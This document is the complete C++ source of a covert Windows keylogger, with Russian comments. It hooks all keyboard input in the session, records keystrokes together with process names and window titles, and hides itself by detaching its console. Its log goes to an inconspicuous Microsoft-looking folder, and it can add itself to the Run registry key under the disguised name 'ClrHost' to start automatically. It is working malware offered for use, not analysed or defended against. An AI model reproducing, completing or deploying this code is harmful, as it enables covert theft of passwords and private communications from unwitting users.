// keylogger.cpp - глобальный кейлоггер на низкоуровневом хуке WH_KEYBOARD_LL
//
// Что делает:
//   - Ставит WH_KEYBOARD_LL: ввод виден во всех процессах сессии, в т.ч. elevated
//   - Пишет только WM_KEYDOWN / WM_SYSKEYDOWN; таймер сбрасывает буфер на диск
//   - На каждое событие берёт GetForegroundWindow() и при смене окна пишет шапку:
//     время | имя процесса | заголовок окна
//   - Раскладка определяется по потоку активного окна, поэтому кириллица
//     пишется как кириллица, а не как vk-коды
//   - Комбинации логируются как <CTRL+A>, <ALT+F4>, <WIN+R>,
//     спецклавиши как <ENTER>, <BS>, <TAB>, <LEFT> и т.д.
//
// Скрытность: подсистема CONSOLE, но консоль сразу освобождается (FreeConsole);
// окна нет, процесс висит только на цикле сообщений. Флаг -v оставляет консоль.
//
// Использование:
//   keylogger.exe                 -> %APPDATA%\Microsoft\CLR\klog.txt
//   keylogger.exe -o D:\k.txt     -> свой путь
//   keylogger.exe -v              -> видимая консоль + путь в stdout
//   keylogger.exe -q              -> прописаться в HKCU\...\Run (автозапуск)
//   keylogger.exe -t              -> самопроверка пайплайна без реального ввода
//   keylogger.exe -d              -> отладочный лог каждого события в файл
//
// Сборка: build_keylogger.bat (MSVC x64, /MT, /GS-)

#define _WIN32_WINNT 0x0A00
#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <string>
#include <vector>
#include <cstdio>

#pragma comment(lib, "advapi32.lib")
#pragma comment(lib, "user32.lib")

// ---------------------------------------------------------------------------
// состояние
// ---------------------------------------------------------------------------
static HANDLE           g_log     = INVALID_HANDLE_VALUE;
static CRITICAL_SECTION g_cs;
static std::wstring     g_pending;           // буфер до сброса на диск
static HWND             g_win     = nullptr; // окно, к которому сейчас пишем
static bool             g_verbose = false;
static bool             g_debug   = false;
static HHOOK            g_hook    = nullptr;

static const size_t kFlushBytes = 64 * 1024; // порог принудительного сброса

// ---------------------------------------------------------------------------
// запись
// ---------------------------------------------------------------------------
static void write_utf8(const std::wstring &s)
{
    if (s.empty() || g_log == INVALID_HANDLE_VALUE)
        return;

    int n = WideCharToMultiByte(CP_UTF8, 0, s.c_str(), static_cast<int>(s.size()),
                                nullptr, 0, nullptr, nullptr);
    if (n <= 0)
        return;
    std::string u(static_cast<size_t>(n), '\0');
    WideCharToMultiByte(CP_UTF8, 0, s.c_str(), static_cast<int>(s.size()),
                        u.data(), n, nullptr, nullptr);
    DWORD wrote = 0;
    WriteFile(g_log, u.data(), static_cast<DWORD>(n), &wrote, nullptr);
}

// вызывается под g_cs
static void flush_locked()
{
    if (g_pending.empty())
        return;
    write_utf8(g_pending);
    g_pending.clear();
}

// вызывается под g_cs
static void append_locked(const std::wstring &s)
{
    if (g_pending.size() + s.size() > kFlushBytes)
        flush_locked();
    g_pending += s;
}

static std::wstring stamp()
{
    SYSTEMTIME st;
    GetLocalTime(&st);
    wchar_t b[64];
    swprintf_s(b, L"%04d-%02d-%02d %02d:%02d:%02d",
               st.wYear, st.wMonth, st.wDay, st.wHour, st.wMinute, st.wSecond);
    return b;
}

static std::wstring proc_name(HWND hwnd)
{
    DWORD pid = 0;
    if (hwnd)
        GetWindowThreadProcessId(hwnd, &pid);
    if (!pid)
        return L"?";
    HANDLE h = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE, pid);
    if (!h)
        return L"pid:" + std::to_wstring(pid);
    wchar_t path[1024];
    DWORD sz = 1024;
    std::wstring out;
    if (QueryFullProcessImageNameW(h, 0, path, &sz))
    {
        const wchar_t *base = wcsrchr(path, L'\\');
        out = base ? base + 1 : path;
    }
    CloseHandle(h);
    if (out.empty())
        out = L"pid:" + std::to_wstring(pid);
    return out;
}

static HWND g_fg = nullptr;

// вызывается под g_cs
static void switch_window_locked(HWND hwnd)
{
    if (hwnd && !IsWindow(hwnd))
        hwnd = nullptr;

    flush_locked();          // хвост предыдущего окна - на диск
    g_fg  = hwnd;
    g_win = hwnd;

    wchar_t title[512] = L"";
    if (hwnd)
        GetWindowTextW(hwnd, title, 512);

    g_pending += L"\r\n--- ";
    g_pending += stamp();
    g_pending += L" | ";
    g_pending += proc_name(hwnd);
    g_pending += L" | ";
    g_pending += title;
    g_pending += L"\r\n";
}

// ---------------------------------------------------------------------------
// трансляция клавиши в текст
// ---------------------------------------------------------------------------
static bool held(int vk)
{
    return (GetAsyncKeyState(vk) & 0x8000) != 0;
}

static std::wstring key_text(DWORD vk, DWORD scan)
{
    const bool shift = held(VK_SHIFT);
    const bool ctrl  = held(VK_CONTROL);
    const bool alt   = held(VK_MENU);
    const bool win   = held(VK_LWIN) || held(VK_RWIN);

    switch (vk)
    {
    case VK_BACK:     return L"<BS>";
    case VK_TAB:      return shift ? L"<SHIFT+TAB>" : L"<TAB>";
    case VK_RETURN:   return L"<ENTER>";
    case VK_ESCAPE:   return L"<ESC>";
    case VK_PRIOR:    return L"<PGUP>";
    case VK_NEXT:     return L"<PGDN>";
    case VK_END:      return L"<END>";
    case VK_HOME:     return L"<HOME>";
    case VK_LEFT:     return L"<LEFT>";
    case VK_UP:       return L"<UP>";
    case VK_RIGHT:    return L"<RIGHT>";
    case VK_DOWN:     return L"<DOWN>";
    case VK_INSERT:   return L"<INS>";
    case VK_DELETE:   return L"<DEL>";
    case VK_SNAPSHOT: return L"<PRTSC>";
    case VK_PAUSE:    return L"<PAUSE>";
    case VK_APPS:     return L"<MENU>";
    case VK_LWIN:
    case VK_RWIN:     return L"<WIN>";
    // модификаторы и локауты отдельно не пишем - это шум,
    // их состояние всё равно учитывается при трансляции
    case VK_SHIFT:
    case VK_LSHIFT:
    case VK_RSHIFT:
    case VK_CONTROL:
    case VK_LCONTROL:
    case VK_RCONTROL:
    case VK_MENU:
    case VK_LMENU:
    case VK_RMENU:
    case VK_CAPITAL:
    case VK_NUMLOCK:
    case VK_SCROLL:
        return L"";
    }

    if (vk >= VK_F1 && vk <= VK_F24)
    {
        wchar_t b[16];
        swprintf_s(b, L"<F%u>", static_cast<unsigned>(vk - VK_F1 + 1));
        return b;
    }

    if (vk >= VK_NUMPAD0 && vk <= VK_NUMPAD9)
    {
        wchar_t b[16];
        swprintf_s(b, L"<KP%u>", static_cast<unsigned>(vk - VK_NUMPAD0));
        return b;
    }

    // комбинации: <CTRL+A>, <ALT+F4>, <WIN+R>
    if (ctrl || alt || win)
    {
        wchar_t name = 0;
        if ((vk >= 'A' && vk <= 'Z') || (vk >= '0' && vk <= '9'))
            name = static_cast<wchar_t>(vk);
        else if (vk == VK_SPACE)
            name = L' ';

        if (name && name != L' ')
        {
            std::wstring s;
            if (ctrl) s += L"CTRL+";
            if (alt)  s += L"ALT+";
            if (win)  s += L"WIN+";
            s += name;
            return L"<" + s + L">";
        }
    }

    // обычный ввод: ToUnicodeEx с раскладкой активного окна
    BYTE ks[256] = {};
    GetKeyboardState(ks);
    ks[VK_SHIFT]   = shift ? 0x80 : 0;
    ks[VK_CONTROL] = 0;
    ks[VK_MENU]    = 0;

    HWND fg = GetForegroundWindow();
    DWORD tid = fg ? GetWindowThreadProcessId(fg, nullptr) : GetCurrentThreadId();
    HKL hkl = GetKeyboardLayout(tid);

    wchar_t buf[16] = {};
    int r = ToUnicodeEx(vk, scan, ks, buf, 16, 0, hkl);
    if (r > 0)
    {
        for (int i = 0; i < r; ++i)
            if (buf[i] < 0x20 && buf[i] != 0)   // служебные не пишем
                return L"";
        return std::wstring(buf, static_cast<size_t>(r));
    }
    // r < 0 - мёртвая клавиша: скомпонуется со следующим символом
    return L"";
}

// ---------------------------------------------------------------------------
// хук
// ---------------------------------------------------------------------------
static LRESULT CALLBACK kb_proc(int code, WPARAM wparam, LPARAM lparam)
{
    if (g_debug && code == HC_ACTION)
    {
        auto *k = reinterpret_cast<KBDLLHOOKSTRUCT *>(lparam);
        wchar_t b[128];
        swprintf_s(b, L"\r\n[dbg] w=0x%llX vk=0x%02lX flags=0x%lX\r\n",
                   (unsigned long long)wparam, k->vkCode, k->flags);
        EnterCriticalSection(&g_cs);
        append_locked(b);
        LeaveCriticalSection(&g_cs);
    }

    if (code == HC_ACTION && (wparam == WM_KEYDOWN || wparam == WM_SYSKEYDOWN))
    {
        auto *k = reinterpret_cast<KBDLLHOOKSTRUCT *>(lparam);
        HWND fg = GetForegroundWindow();

        EnterCriticalSection(&g_cs);
        if (fg != g_fg)
            switch_window_locked(fg);
        std::wstring t = key_text(k->vkCode, k->scanCode);
        if (!t.empty())
            append_locked(t);
        LeaveCriticalSection(&g_cs);
    }
    return CallNextHookEx(nullptr, code, wparam, lparam);
}

// ---------------------------------------------------------------------------
// файл лога
// ---------------------------------------------------------------------------
static bool make_dir(const std::wstring &p)
{
    if (CreateDirectoryW(p.c_str(), nullptr))
        return true;
    return GetLastError() == ERROR_ALREADY_EXISTS;
}

static bool open_log(const std::wstring &path)
{
    g_log = CreateFileW(path.c_str(), FILE_APPEND_DATA,
                        FILE_SHARE_READ | FILE_SHARE_WRITE, nullptr,
                        OPEN_ALWAYS, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (g_log == INVALID_HANDLE_VALUE)
        return false;

    LARGE_INTEGER sz{};
    if (GetFileSizeEx(g_log, &sz) && sz.QuadPart == 0)
    {
        const BYTE bom[3] = { 0xEF, 0xBB, 0xBF };
        DWORD w = 0;
        WriteFile(g_log, bom, 3, &w, nullptr);
    }
    return true;
}

// Куда пробуем писать, по порядку. Первый живой путь и выигрывает.
// Основной - %APPDATA%\Microsoft\CLR: не бросается в глаза.
static std::vector<std::wstring> candidate_paths()
{
    std::vector<std::wstring> v;
    wchar_t buf[MAX_PATH] = L"";

    if (GetEnvironmentVariableW(L"APPDATA", buf, MAX_PATH))
    {
        std::wstring base = std::wstring(buf) + L"\\Microsoft\\CLR";
        make_dir(base);
        v.push_back(base + L"\\klog.txt");
    }

    if (GetEnvironmentVariableW(L"LOCALAPPDATA", buf, MAX_PATH))
    {
        std::wstring base = std::wstring(buf) + L"\\Microsoft\\CLR";
        make_dir(base);
        v.push_back(base + L"\\klog.txt");
    }

    if (GetTempPathW(MAX_PATH, buf))
        v.push_back(std::wstring(buf) + L"klog.txt");

    wchar_t self[MAX_PATH] = L"";
    if (GetModuleFileNameW(nullptr, self, MAX_PATH))
    {
        std::wstring d = self;
        size_t sl = d.find_last_of(L'\\');
        if (sl != std::wstring::npos)
            v.push_back(d.substr(0, sl) + L"\\klog.txt");
    }
    return v;
}

// автозапуск: HKCU\Software\Microsoft\Windows\CurrentVersion\Run
static bool install_run()
{
    wchar_t self[MAX_PATH] = L"";
    if (!GetModuleFileNameW(nullptr, self, MAX_PATH))
        return false;
    std::wstring cmd = L"\"" + std::wstring(self) + L"\"";

    HKEY hk = nullptr;
    LONG r = RegCreateKeyExW(HKEY_CURRENT_USER,
                             L"Software\\Microsoft\\Windows\\CurrentVersion\\Run",
                             0, nullptr, 0, KEY_SET_VALUE, nullptr, &hk, nullptr);
    if (r != ERROR_SUCCESS)
        return false;

    r = RegSetValueExW(hk, L"ClrHost", 0, REG_SZ,
                       reinterpret_cast<const BYTE *>(cmd.c_str()),
                       static_cast<DWORD>((cmd.size() + 1) * sizeof(wchar_t)));
    RegCloseKey(hk);
    return r == ERROR_SUCCESS;
}

// ---------------------------------------------------------------------------
// Самопроверка: гоняет события через ту же процедуру хука, минуя инъекцию
// ввода (в изолированных сессиях SendInput блокируется). Проверяет установку
// хука, трансляцию клавиш, шапку окна и запись в файл.
// ---------------------------------------------------------------------------
static int selftest(const std::wstring &path)
{
    struct step { DWORD vk; DWORD scan; };
    const step seq[] = {
        { 'H', 0x23 }, { 'E', 0x12 }, { 'L', 0x26 }, { 'L', 0x26 }, { 'O', 0x18 },
        { VK_SPACE, 0x39 },
        { '1', 0x02 }, { '2', 0x03 }, { '3', 0x04 },
        { VK_RETURN, 0x1C },
        { VK_BACK, 0x0E },
        { VK_TAB, 0x0F },
        { VK_LEFT, 0x4B },
        { VK_F5, 0x3F },
    };

    HHOOK h = SetWindowsHookExW(WH_KEYBOARD_LL, kb_proc, GetModuleHandleW(nullptr), 0);
    if (!h)
    {
        wprintf(L"[-] хук не встал: %lu\n", GetLastError());
        return 1;
    }
    wprintf(L"[+] хук установлен %p\n", (void *)h);

    for (const step &s : seq)
    {
        KBDLLHOOKSTRUCT k{};
        k.vkCode = s.vk;
        k.scanCode = s.scan;
        kb_proc(HC_ACTION, WM_KEYDOWN, reinterpret_cast<LPARAM>(&k));
    }

    EnterCriticalSection(&g_cs);
    if (!g_win)
        switch_window_locked(g_fg);
    flush_locked();
    LeaveCriticalSection(&g_cs);

    UnhookWindowsHookEx(h);
    CloseHandle(g_log);
    g_log = INVALID_HANDLE_VALUE;

    // читаем обратно
    HANDLE r = CreateFileW(path.c_str(), GENERIC_READ, FILE_SHARE_READ, nullptr,
                           OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (r == INVALID_HANDLE_VALUE)
    {
        wprintf(L"[-] не открыть лог: %lu\n", GetLastError());
        return 1;
    }
    char buf[8192] = {};
    DWORD got = 0;
    ReadFile(r, buf, sizeof(buf) - 1, &got, nullptr);
    CloseHandle(r);

    int n = MultiByteToWideChar(CP_UTF8, 0, buf, static_cast<int>(got), nullptr, 0);
    std::wstring w(static_cast<size_t>(n), L'\0');
    MultiByteToWideChar(CP_UTF8, 0, buf, static_cast<int>(got), w.data(), n);
    wprintf(L"--- лог %ls ---\n%ls\n", path.c_str(), w.c_str());
    return 0;
}

// ---------------------------------------------------------------------------
int wmain(int argc, wchar_t **argv)
{
    std::wstring path;
    bool install = false;
    bool test = false;

    for (int i = 1; i < argc; ++i)
    {
        std::wstring a = argv[i];
        if (a == L"-v")
            g_verbose = true;
        else if (a == L"-q")
            install = true;
        else if (a == L"-t")
            test = g_verbose = true;
        else if (a == L"-d")
            g_debug = true;
        else if ((a == L"-o" || a == L"--out") && i + 1 < argc)
            path = argv[++i];
        else if (a.rfind(L"--out=", 0) == 0)
            path = a.substr(6);
    }

    if (!g_verbose)
        FreeConsole();       // никакого окна

    // один экземпляр на сессию
    HANDLE single = CreateMutexW(nullptr, FALSE, L"Local\\klog_singleton_9f3a");
    DWORD merr = GetLastError();

    if (path.empty())
    {
        // перебираем кандидатов, пока какой-нибудь не откроется на запись
        for (const std::wstring &c : candidate_paths())
        {
            if (open_log(c))
            {
                path = c;
                break;
            }
        }
        if (path.empty())
        {
            if (g_verbose)
                wprintf(L"[-] нет доступного пути для лога\n");
            return 1;
        }
    }
    else if (!open_log(path))
    {
        DWORD e = GetLastError();
        if (g_verbose)
            wprintf(L"[-] не открыть лог '%ls' (err=%lu)\n", path.c_str(), e);
        return 1;
    }

    if (single && merr == ERROR_ALREADY_EXISTS)
    {
        if (g_verbose)
            wprintf(L"[*] уже запущен\n");
        return 0;
    }

    if (install && !install_run() && g_verbose)
        wprintf(L"[!] автозапуск не прописался\n");

    InitializeCriticalSection(&g_cs);

    if (test)
        return selftest(path);

    EnterCriticalSection(&g_cs);
    wchar_t host[128] = L"";
    DWORD hlen = 128;
    GetComputerNameW(host, &hlen);
    wchar_t user[128] = L"";
    DWORD ulen = 128;
    GetUserNameW(user, &ulen);
    std::wstring head = L"\r\n===== keylogger start ";
    head += stamp();
    head += L" | ";
    head += host;
    head += L" | ";
    head += user;
    head += L" | file=";
    head += path;
    head += L" =====\r\n";
    append_locked(head);
    flush_locked();
    LeaveCriticalSection(&g_cs);

    if (g_verbose)
        wprintf(L"[*] лог: %ls\n", path.c_str());

    g_hook = SetWindowsHookExW(WH_KEYBOARD_LL, kb_proc, GetModuleHandleW(nullptr), 0);
    if (!g_hook)
    {
        if (g_verbose)
            wprintf(L"[-] SetWindowsHookEx 0x%08lX\n", GetLastError());
        EnterCriticalSection(&g_cs);
        append_locked(L"[!] хук не установлен\r\n");
        flush_locked();
        LeaveCriticalSection(&g_cs);
        return 2;
    }

    if (g_debug)
    {
        EnterCriticalSection(&g_cs);
        wchar_t b[128];
        swprintf_s(b, L"\r\n[dbg] hook=%p err=%lu started\r\n",
                   (void *)g_hook, GetLastError());
        append_locked(b);
        flush_locked();
        LeaveCriticalSection(&g_cs);
    }

    SetTimer(nullptr, 1, 250, nullptr);   // сброс буфера 4 раза в секунду

    SetConsoleCtrlHandler([](DWORD) -> BOOL
    {
        EnterCriticalSection(&g_cs);
        flush_locked();
        LeaveCriticalSection(&g_cs);
        return FALSE;   // пусть умрёт штатно
    }, TRUE);

    MSG msg;
    while (GetMessageW(&msg, nullptr, 0, 0) > 0)
    {
        if (msg.message == WM_TIMER && msg.hwnd == nullptr && msg.wParam == 1)
        {
            EnterCriticalSection(&g_cs);
            flush_locked();
            LeaveCriticalSection(&g_cs);
            continue;
        }
        TranslateMessage(&msg);
        DispatchMessageW(&msg);
    }

    EnterCriticalSection(&g_cs);
    flush_locked();
    LeaveCriticalSection(&g_cs);

    UnhookWindowsHookEx(g_hook);
    CloseHandle(g_log);
    DeleteCriticalSection(&g_cs);
    if (single)
        CloseHandle(single);
    return 0;
}
